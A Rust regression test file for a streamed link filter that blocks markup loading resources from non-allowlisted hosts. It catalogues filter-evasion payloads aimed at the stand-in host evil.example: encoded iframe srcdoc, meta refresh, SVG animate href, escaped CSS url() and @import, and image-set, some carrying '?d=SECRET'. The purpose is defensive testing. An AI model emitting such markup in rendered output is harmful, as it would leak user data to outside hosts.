//! Follow-up regression tests for the streamed link filter after `EM-02d`.
//!
//! An adversarial review of the `EM-02d` change found markup that makes a
//! browser fetch from, or navigate to, a host outside the allowlist while the
//! filter passed it (review finding 3), a link tail that was rescanned in full
//! on every push (finding 11), and an accepted false positive (finding 12).
//! Every input is checked under the allowlist `{docs.internal.example}`: whole,
//! split in two at every offset with streaming on and off, one character at a
//! time, inside surrounding prose, and behind enough padding that it crosses
//! the link tracker's window.

// Test helpers outside `#[test]` functions assert and do plain arithmetic too,
// which the workspace lints allow only inside test functions.
#![allow(
    clippy::unwrap_used,
    clippy::expect_used,
    clippy::panic,
    clippy::arithmetic_side_effects
)]

use std::collections::BTreeSet;
use std::time::{Duration, Instant};

use tatarus_inspection::{
    StreamAction, StreamFilter, StreamFilterConfig, StreamFindingKind, scan_whole_tool_result,
};

fn allowed_hosts() -> BTreeSet<String> {
    BTreeSet::from(["docs.internal.example".to_owned()])
}

fn new_filter(streaming_enabled: bool) -> StreamFilter {
    StreamFilter::new(StreamFilterConfig {
        streaming_enabled,
        allowed_link_hosts: allowed_hosts(),
        ..StreamFilterConfig::default()
    })
}

/// Runs `chunks` through a fresh filter and calls `finish` if nothing ended
/// the stream. Returns what was released and the finding, if any.
fn run(chunks: &[&str], streaming_enabled: bool) -> (String, Option<StreamFindingKind>) {
    let mut filter = new_filter(streaming_enabled);
    let mut released = String::new();
    for chunk in chunks {
        match filter.push_chunk(chunk) {
            StreamAction::Emit(text) => released.push_str(&text),
            StreamAction::WithholdAndNotice { finding, .. }
            | StreamAction::BlockAndReset { finding, .. } => return (released, Some(finding)),
            StreamAction::BufferLimitExceeded => panic!("unexpected buffer limit"),
        }
    }
    match filter.finish() {
        StreamAction::Emit(text) => {
            released.push_str(&text);
            (released, None)
        }
        StreamAction::WithholdAndNotice { finding, .. }
        | StreamAction::BlockAndReset { finding, .. } => (released, Some(finding)),
        StreamAction::BufferLimitExceeded => panic!("unexpected buffer limit"),
    }
}

fn chars_of(text: &str) -> Vec<String> {
    text.chars().map(String::from).collect()
}

fn pieces_of(text: &str, len: usize) -> Vec<String> {
    let mut out = Vec::new();
    let mut rest = text;
    while !rest.is_empty() {
        let mut cut = len.min(rest.len());
        while !rest.is_char_boundary(cut) {
            cut += 1;
        }
        let (head, tail) = rest.split_at(cut);
        out.push(head.to_owned());
        rest = tail;
    }
    out
}

fn as_strs(pieces: &[String]) -> Vec<&str> {
    pieces.iter().map(String::as_str).collect()
}

fn is_link(finding: Option<&StreamFindingKind>) -> bool {
    matches!(finding, Some(StreamFindingKind::DisallowedLink { .. }))
}

/// Prose long enough to push the markup across the 2 KiB link window.
fn long_padding() -> String {
    "The quarterly summary follows in the next section of this reply. ".repeat(34)
}

/// Asserts the filter flags `markup` as a disallowed link however it arrives,
/// and never releases the destination before the finding.
fn assert_flagged_everywhere(label: &str, markup: &str) {
    let allowed = allowed_hosts();
    let whole = scan_whole_tool_result(markup, Some(&allowed));
    assert!(
        is_link(whole.as_ref()),
        "{label}: whole scan passed {markup:?} (got {whole:?})"
    );
    for split in (0..=markup.len()).filter(|&i| markup.is_char_boundary(i)) {
        let (first, second) = markup.split_at(split);
        for streaming_enabled in [true, false] {
            let (_, finding) = run(&[first, second], streaming_enabled);
            assert!(
                is_link(finding.as_ref()),
                "{label}: {markup:?} split at {split} (streaming={streaming_enabled}) \
                 passed: {finding:?}"
            );
        }
    }
    let wrapped = format!("Here is the summary you asked for.\n\n{markup}\n\nLet me know.");
    let padded = format!("{}{markup} and that is all.", long_padding());
    for (how, text, chunk_lens) in [
        ("bare", markup, &[1usize][..]),
        ("in prose", wrapped.as_str(), &[1, 3][..]),
        ("padded", padded.as_str(), &[7, 64, 1_000][..]),
    ] {
        assert!(
            is_link(scan_whole_tool_result(text, Some(&allowed)).as_ref()),
            "{label}: whole scan {how} passed"
        );
        for &chunk_len in chunk_lens {
            let pieces = if chunk_len == 1 {
                chars_of(text)
            } else {
                pieces_of(text, chunk_len)
            };
            for streaming_enabled in [true, false] {
                let (released, finding) = run(&as_strs(&pieces), streaming_enabled);
                assert!(
                    is_link(finding.as_ref()),
                    "{label}: {how} in {chunk_len}-byte chunks \
                     (streaming={streaming_enabled}) passed: {finding:?}"
                );
                assert!(
                    !released.to_ascii_lowercase().contains("evil.example"),
                    "{label}: {how} in {chunk_len}-byte chunks released the destination \
                     before the finding: {released:?}"
                );
            }
        }
    }
}

/// Asserts the filter releases `markup` unchanged however it arrives.
fn assert_passes_everywhere(label: &str, markup: &str) {
    let allowed = allowed_hosts();
    assert_eq!(
        scan_whole_tool_result(markup, Some(&allowed)),
        None,
        "{label}: whole scan refused {markup:?}"
    );
    for split in (0..=markup.len()).filter(|&i| markup.is_char_boundary(i)) {
        let (first, second) = markup.split_at(split);
        for streaming_enabled in [true, false] {
            let (released, finding) = run(&[first, second], streaming_enabled);
            assert_eq!(
                (released.as_str(), finding),
                (markup, None),
                "{label}: {markup:?} split at {split} (streaming={streaming_enabled})"
            );
        }
    }
    let wrapped = format!("Here is the summary you asked for.\n\n{markup}\n\nLet me know.");
    let padded = format!("{}{markup} and that is all.", long_padding());
    for (how, text, chunk_len) in [
        ("bare", markup, 1usize),
        ("in prose", wrapped.as_str(), 1),
        ("padded", padded.as_str(), 7),
    ] {
        assert_eq!(
            scan_whole_tool_result(text, Some(&allowed)),
            None,
            "{label}: whole scan {how} refused"
        );
        let pieces = if chunk_len == 1 {
            chars_of(text)
        } else {
            pieces_of(text, chunk_len)
        };
        for streaming_enabled in [true, false] {
            let (released, finding) = run(&as_strs(&pieces), streaming_enabled);
            assert_eq!(
                (released.as_str(), finding),
                (text, None),
                "{label}: {how} in {chunk_len}-byte chunks (streaming={streaming_enabled})"
            );
        }
    }
}

fn assert_all_flagged(cases: &[(&str, &str)]) {
    for (label, markup) in cases {
        assert_flagged_everywhere(label, markup);
    }
}

// ============================================================================
// Finding 3: markup a browser fetches from, or navigates to, a disallowed host
// ============================================================================

#[test]
fn finding3_srcdoc_is_decoded_and_rescanned_as_html() {
    assert_all_flagged(&[
        (
            "srcdoc with `&lt;`: the decoded document loads the image",
            "<iframe srcdoc=\"&lt;img src=https://evil.example/x&gt;\"></iframe>",
        ),
        (
            "srcdoc with decimal `&#60;`",
            "<iframe srcdoc=\"&#60;img src=https://evil.example/x&#62;\"></iframe>",
        ),
        (
            "srcdoc with hexadecimal `&#x3C;`",
            "<iframe srcdoc=\"&#x3C;img src=https://evil.example/x&#x3E;\"></iframe>",
        ),
        (
            "single-quoted srcdoc",
            "<iframe srcdoc='&lt;img src=https://evil.example/x&gt;'></iframe>",
        ),
        (
            "upper-case `&LT;` reference",
            "<iframe srcdoc=\"&LT;img src=https://evil.example/x&GT;\"></iframe>",
        ),
        (
            "unquoted srcdoc with an encoded space",
            "<iframe srcdoc=&lt;img&#32;src=https://evil.example/x&gt;></iframe>",
        ),
        (
            "quoted URL inside srcdoc",
            "<iframe srcdoc=\"&lt;img src=&quot;https://evil.example/x&quot;&gt;\"></iframe>",
        ),
        (
            "meta refresh inside srcdoc navigates the frame",
            "<iframe srcdoc=\"&lt;meta http-equiv=refresh \
             content=&quot;0;url=https://evil.example/x&quot;&gt;\"></iframe>",
        ),
        (
            "CSS inside srcdoc",
            "<iframe srcdoc=\"&lt;p style=&quot;background:url(https://evil.example/x)&quot;&gt;\
             \"></iframe>",
        ),
        (
            "srcdoc nested in srcdoc, encoded twice",
            "<iframe srcdoc=\"&lt;iframe srcdoc=&quot;&amp;lt;img \
             src=https://evil.example/x&amp;gt;&quot;&gt;\"></iframe>",
        ),
    ]);
}

#[test]
fn finding3_imagesrcset_on_link_is_checked_like_srcset() {
    assert_all_flagged(&[
        (
            "preload fetch of an image candidate",
            "<link rel=preload as=image imagesrcset=\"https://evil.example/x?d=SECRET 1x\">",
        ),
        (
            "second imagesrcset candidate",
            "<link rel=preload as=image imagesrcset=\"https://docs.internal.example/a.png 1x, \
             https://evil.example/b.png 2x\">",
        ),
        (
            "unquoted imagesrcset",
            "<link rel=preload as=image imagesrcset=https://evil.example/x.png>",
        ),
    ]);
}

#[test]
fn finding3_meta_refresh_content_is_parsed_as_a_navigation() {
    assert_all_flagged(&[
        (
            "refresh with `url=`",
            "<meta http-equiv=refresh content=\"0;url=https://evil.example/x?d=SECRET\">",
        ),
        (
            "refresh without `url=`",
            "<meta http-equiv=refresh content=\"0;https://evil.example/x?d=SECRET\">",
        ),
        (
            "upper-case `URL`, spaces and a quoted URL",
            "<meta http-equiv=\"Refresh\" content=\"0; URL = 'https://evil.example/x'\">",
        ),
        (
            "comma separator",
            "<meta http-equiv=refresh content=\"5, url=https://evil.example/x\">",
        ),
        (
            "content before http-equiv",
            "<meta content=\"0;url=https://evil.example/x\" http-equiv=refresh>",
        ),
        (
            "fractional delay and a scheme-relative URL",
            "<meta http-equiv=refresh content=\".5;url=//evil.example/x\">",
        ),
        (
            "encoded colon in the URL",
            "<meta http-equiv=refresh content=\"0;url=https&colon;//evil.example/x\">",
        ),
        (
            "no delimiter after the delay",
            "<meta http-equiv=refresh content=\"0 https://evil.example/x\">",
        ),
        (
            "http-equiv after other attributes, with an encoded value",
            "<meta content=\"0;url=https://evil.example/x\" name=x \
             HTTP-EQUIV=\"&#114;efresh\">",
        ),
    ]);
}

#[test]
fn finding3_svg_set_and_animate_href_values_are_checked() {
    assert_all_flagged(&[
        (
            "`set` assigns href; the image fetches it",
            "<svg><image><set attributeName=href to=\"https://evil.example/x\"/></image></svg>",
        ),
        (
            "`animate` values",
            "<svg><image><animate attributeName=href values=\"https://evil.example/x\"/>\
             </image></svg>",
        ),
        (
            "`animate` from",
            "<svg><image><animate attributeName=href from=\"https://evil.example/x\" to=\"/y\" \
             dur=1s /></image></svg>",
        ),
        (
            "`animate` to",
            "<svg><image><animate attributeName=href from=\"/y\" to=\"https://evil.example/x\" \
             dur=1s /></image></svg>",
        ),
        (
            "`animate` by",
            "<svg><image><animate attributeName=href by=\"https://evil.example/x\"/></image></svg>",
        ),
        (
            "second entry of a values list on xlink:href",
            "<svg><image><animate attributeName=\"xlink:href\" \
             values=\"https://docs.internal.example/a;https://evil.example/b\"/></image></svg>",
        ),
        (
            "`set` on an SVG anchor; a click navigates",
            "<svg><a><set attributeName=href to=https://evil.example/x /><text>t</text></a></svg>",
        ),
    ]);
}

#[test]
fn finding3_css_in_style_attributes_is_read_after_entity_decoding() {
    assert_all_flagged(&[
        (
            "`&quot;` quotes the URL",
            "<p style=\"background:url(&quot;https://evil.example/x&quot;)\">x</p>",
        ),
        (
            "`&#34;`",
            "<p style=\"background:url(&#34;https://evil.example/x&#34;)\">x</p>",
        ),
        (
            "`&apos;`",
            "<p style=\"background:url(&apos;https://evil.example/x&apos;)\">x</p>",
        ),
        (
            "`&#39;`",
            "<p style=\"background:url(&#39;https://evil.example/x&#39;)\">x</p>",
        ),
        (
            "`&#x27;`",
            "<p style=\"background:url(&#x27;https://evil.example/x&#x27;)\">x</p>",
        ),
        (
            "`ur&#x6c;(`",
            "<p style=\"background:ur&#x6c;(https://evil.example/x)\">x</p>",
        ),
        (
            "`url&lpar;`",
            "<p style=\"background:url&lpar;https://evil.example/x)\">x</p>",
        ),
        (
            "`url&#40;`",
            "<p style=\"background:url&#40;https://evil.example/x)\">x</p>",
        ),
        (
            "`url&#x28;`",
            "<p style=\"background:url&#x28;https://evil.example/x)\">x</p>",
        ),
        (
            "legacy `&quot` without a semicolon",
            "<p style=\"background:url(&quot https://evil.example/x&quot )\">x</p>",
        ),
    ]);
}

#[test]
fn finding3_css_escapes_form_url_functions_in_style_elements() {
    assert_all_flagged(&[
        (
            "`\\75 rl(`",
            "<style>body{background:\\75 rl(https://evil.example/x)}</style>",
        ),
        (
            "`u\\72 l(`",
            "<style>body{background:u\\72 l(https://evil.example/x)}</style>",
        ),
        (
            "`U\\52 L(`",
            "<style>body{background:U\\52 L(https://evil.example/x)}</style>",
        ),
        (
            "`\\000075rl(` with six hex digits",
            "<style>body{background:\\000075rl(https://evil.example/x)}</style>",
        ),
        (
            "`u\\rl(` with a plain escape",
            "<style>body{background:u\\rl(https://evil.example/x)}</style>",
        ),
    ]);
}

#[test]
fn finding3_css_import_is_followed_by_any_token() {
    assert_all_flagged(&[
        (
            "`@import\"..\"` without a space",
            "<style>@import\"https://evil.example/x.css\";</style>",
        ),
        (
            "`@import'..'`",
            "<style>@import'https://evil.example/x.css';</style>",
        ),
        (
            "comment between `@import` and the string",
            "<style>@import/**/\"https://evil.example/x.css\";</style>",
        ),
        (
            "escaped `@\\69mport`",
            "<style>@\\69mport \"https://evil.example/x.css\";</style>",
        ),
        (
            "upper-case `@IMPORT` and a url function",
            "<style>@IMPORT url(https://evil.example/x.css);</style>",
        ),
    ]);
}

#[test]
fn finding3_css_image_set_strings_are_urls() {
    assert_all_flagged(&[
        (
            "`image-set` string",
            "<p style=\"background-image:image-set('https://evil.example/x' 1x)\">x</p>",
        ),
        (
            "`-webkit-image-set` string",
            "<p style=\"background-image:-webkit-image-set('https://evil.example/x' 1x)\">x</p>",
        ),
        (
            "second `image-set` candidate",
            "<p style=\"background-image:image-set('/a.png' 1x, \
             \"https://evil.example/b.png\" 2x)\">x</p>",
        ),
        (
            "`image-set` with `&quot;`",
            "<p style=\"background-image:image-set(&quot;https://evil.example/x&quot; 1x)\">x</p>",
        ),
    ]);
}

#[test]
fn finding3_css_string_line_continuation_is_removed() {
    assert_all_flagged(&[
        (
            "backslash-newline inside a CSS string",
            "<p style=\"background:url('ht\\\ntps://evil.example/x')\">x</p>",
        ),
        (
            "backslash-CRLF inside an @import string",
            "<style>@import \"https://evil.\\\r\nexample/x.css\";</style>",
        ),
    ]);
}

#[test]
fn finding3_svg_style_is_foreign_content_and_decodes_entities() {
    assert_all_flagged(&[
        (
            "SVG `<style>` @import with `&quot;`",
            "<svg><style>@import &quot;https://evil.example/x.css&quot;;</style></svg>",
        ),
        (
            "SVG `<style>` with `ur&#x6c;(`",
            "<svg><style>*{background:ur&#x6c;(https://evil.example/x)}</style></svg>",
        ),
    ]);
}

#[test]
fn finding3_css_backslash_newline_outside_a_string_is_a_token_of_its_own() {
    // Outside a string, a backslash before a newline is no escape: `url(`
    // after it is not part of the word before it.
    assert_all_flagged(&[
        (
            "encoded `url(` after `a\\` and a newline",
            "<p style=\"--a:a\\&#10;u&#114;l(https://evil.example/x)\">x</p>",
        ),
        (
            "escaped `url(` after `a\\` and a newline",
            "<style>p{--a:a\\\n\\75 rl(https://evil.example/x)}</style>",
        ),
    ]);
}

#[test]
fn finding3_encoded_separators_split_list_attributes() {
    // The tokenizer decodes an attribute value before the list in it is split.
    assert_all_flagged(&[
        (
            "`&#44;` between srcset candidates",
            "<img srcset=\"https://docs.internal.example/a.png 1x&#44;\
             https://evil.example/b.png 2x\">",
        ),
        (
            "`&comma;` between imagesrcset candidates",
            "<link rel=preload as=image imagesrcset=\"/a.png 1x&comma;\
             https://evil.example/b.png 2x\">",
        ),
        (
            "`&#32;` between ping URLs",
            "<a href=/x ping=\"/p&#32;https://evil.example/q\">x</a>",
        ),
        (
            "`&#59` without a semicolon between SMIL values",
            "<svg><image><animate attributeName=href \
             values=\"/a&#59https://evil.example/b\"/></image></svg>",
        ),
    ]);
}

#[test]
fn finding3_a_forming_css_opener_fails_closed_before_it_leaves_the_window() {
    // A numeric reference takes any number of leading zeros, so `ur&#0…0108;(`
    // can keep `url(` unfinished for longer than the link window.
    let markup = format!(
        "<p style=\"background:ur&#{}108;(https://evil.example/x)\">x</p>",
        "0".repeat(3_000)
    );
    let allowed = allowed_hosts();
    assert!(is_link(
        scan_whole_tool_result(&markup, Some(&allowed)).as_ref()
    ));
    let padded = format!("{}{markup} and that is all.", long_padding());
    for text in [markup.as_str(), padded.as_str()] {
        for chunk_len in [1usize, 7, 64, 1_000] {
            let pieces = pieces_of(text, chunk_len);
            for streaming_enabled in [true, false] {
                let (released, finding) = run(&as_strs(&pieces), streaming_enabled);
                assert!(
                    is_link(finding.as_ref()),
                    "{chunk_len}-byte chunks (streaming={streaming_enabled}) passed: {finding:?}"
                );
                assert!(
                    !released.contains("ur&#0"),
                    "{chunk_len}-byte chunks released the forming opener"
                );
            }
        }
    }
}

#[test]
fn finding3_benign_style_meta_srcdoc_and_svg_markup_still_passes() {
    for (label, markup) in [
        ("inline colour", "<p style=\"color:red\">red</p>"),
        (
            "style element without a URL",
            "<style>p{color:red;margin:0 auto}h1{font-weight:bold}</style>",
        ),
        (
            "relative background",
            "<style>body{background:url(/img/bg.png)}</style>",
        ),
        (
            "allowed background with `&quot;`",
            "<p style=\"background:url(&quot;https://docs.internal.example/bg.png&quot;)\">x</p>",
        ),
        (
            "allowed import",
            "<style>@import \"https://docs.internal.example/site.css\";</style>",
        ),
        (
            "allowed and relative image-set",
            "<p style=\"background-image:image-set('/a.png' 1x, \
             'https://docs.internal.example/b.png' 2x)\">x</p>",
        ),
        (
            "viewport meta",
            "<meta name=\"viewport\" content=\"width=device-width, initial-scale=1\">",
        ),
        (
            "description meta",
            "<meta name=\"description\" content=\"A 3-step guide: install, configure, run.\">",
        ),
        (
            "description shaped like a refresh, in a tag without http-equiv",
            "<meta name=\"description\" content=\"10 tips: install, configure, run.\">",
        ),
        (
            "refresh of the same page",
            "<meta http-equiv=\"refresh\" content=\"30\">",
        ),
        (
            "refresh to an allowed host",
            "<meta http-equiv=refresh content=\"0;url=https://docs.internal.example/next\">",
        ),
        (
            "plain srcdoc",
            "<iframe srcdoc=\"&lt;p&gt;Hello &amp;amp; welcome&lt;/p&gt;\"></iframe>",
        ),
        (
            "srcdoc with a relative image",
            "<iframe srcdoc=\"&lt;img src=/logo.png alt=&quot;logo&quot;&gt;\"></iframe>",
        ),
        (
            "SVG animation of a number",
            "<svg><circle r=5><animate attributeName=r from=5 to=10 dur=1s \
             repeatCount=indefinite /></circle></svg>",
        ),
        (
            "srcset with encoded ampersands in its query strings",
            "<img srcset=\"/a.png?x=1&amp;y=2 1x, \
             https://docs.internal.example/b.png?s=1&amp;t=2 2x\">",
        ),
        (
            "relative and allowed imagesrcset",
            "<link rel=preload as=image imagesrcset=\"/a.png 1x, \
             https://docs.internal.example/b.png 2x\">",
        ),
        (
            "prose about CSS",
            "Use @import in CSS to pull in another sheet, and image-set for resolutions.",
        ),
        (
            "prose with named references",
            "Prices went up &mdash; see the table&hellip; AT&amp;T and Q&A &copy; 2026.",
        ),
    ] {
        assert_passes_everywhere(label, markup);
    }
}

// ============================================================================
// Finding 11: the link tail is not rescanned in full on every push
// ============================================================================

/// Streams `text` one byte at a time and returns how long it took and the
/// finding, if any. Stops at the first finding.
fn time_one_byte_at_a_time(text: &str) -> (Duration, Option<StreamFindingKind>) {
    let mut filter = new_filter(true);
    let started = Instant::now();
    for piece in chars_of(text) {
        match filter.push_chunk(&piece) {
            StreamAction::Emit(_) => {}
            StreamAction::WithholdAndNotice { finding, .. }
            | StreamAction::BlockAndReset { finding, .. } => {
                return (started.elapsed(), Some(finding));
            }
            StreamAction::BufferLimitExceeded => panic!("unexpected buffer limit"),
        }
    }
    let finding = match filter.finish() {
        StreamAction::Emit(_) => None,
        StreamAction::WithholdAndNotice { finding, .. }
        | StreamAction::BlockAndReset { finding, .. } => Some(finding),
        StreamAction::BufferLimitExceeded => panic!("unexpected buffer limit"),
    };
    (started.elapsed(), finding)
}

#[test]
fn finding11_link_openers_streamed_one_byte_at_a_time_cost_bounded_work() {
    // An unclosed Markdown destination that never settles: every byte used to
    // rescan the whole 2 KiB tail, and every `](` in it.
    let openers = "](".repeat(8_192);
    let (elapsed, finding) = time_one_byte_at_a_time(&openers);
    assert!(
        is_link(finding.as_ref()),
        "an unsettled destination fails closed: {finding:?}"
    );
    // The bound is loose enough for a debug build on a busy machine; before
    // the fix a release build alone spent more than two seconds here.
    assert!(
        elapsed < Duration::from_secs(3),
        "`](` one byte at a time took {elapsed:?}"
    );

    // A sustained form that never fails closed.
    let mut sustained = String::new();
    while sustained.len() < 64 * 1024 {
        sustained.push_str("<a ");
        for _ in 0..250 {
            sustained.push_str("src=");
        }
        sustained.push(' ');
    }
    let (elapsed, _) = time_one_byte_at_a_time(&sustained);
    assert!(
        elapsed < Duration::from_secs(10),
        "64 KiB of `src=` one byte at a time took {elapsed:?}"
    );

    // Ordinary link-heavy output pays roughly what the prose scan pays.
    let mut benign = String::new();
    while benign.len() < 64 * 1024 {
        benign.push_str(
            "See [the guide](https://docs.internal.example/guide) and <a href=\"/x\">x</a>. \
             <img src=\"https://docs.internal.example/i.png\" alt=\"i\"> ",
        );
    }
    let (elapsed, finding) = time_one_byte_at_a_time(&benign);
    assert_eq!(finding, None);
    assert!(
        elapsed < Duration::from_secs(10),
        "64 KiB of links one byte at a time took {elapsed:?}"
    );
}

// ============================================================================
// Finding 12: accepted false positive
// ============================================================================

/// Markup inside a quoted attribute value is read as a tag on purpose: the
/// filter cannot know how a renderer parses a `<`, so it errs toward a URL
/// (`EM-02d`). A browser loads nothing here, but the filter flags it.
#[test]
fn finding12_markup_inside_a_title_is_flagged_by_design() {
    let markup = "<span title=\"use <img src=https://other.example/a> here\">t</span>";
    let allowed = allowed_hosts();
    assert!(is_link(
        scan_whole_tool_result(markup, Some(&allowed)).as_ref()
    ));
}
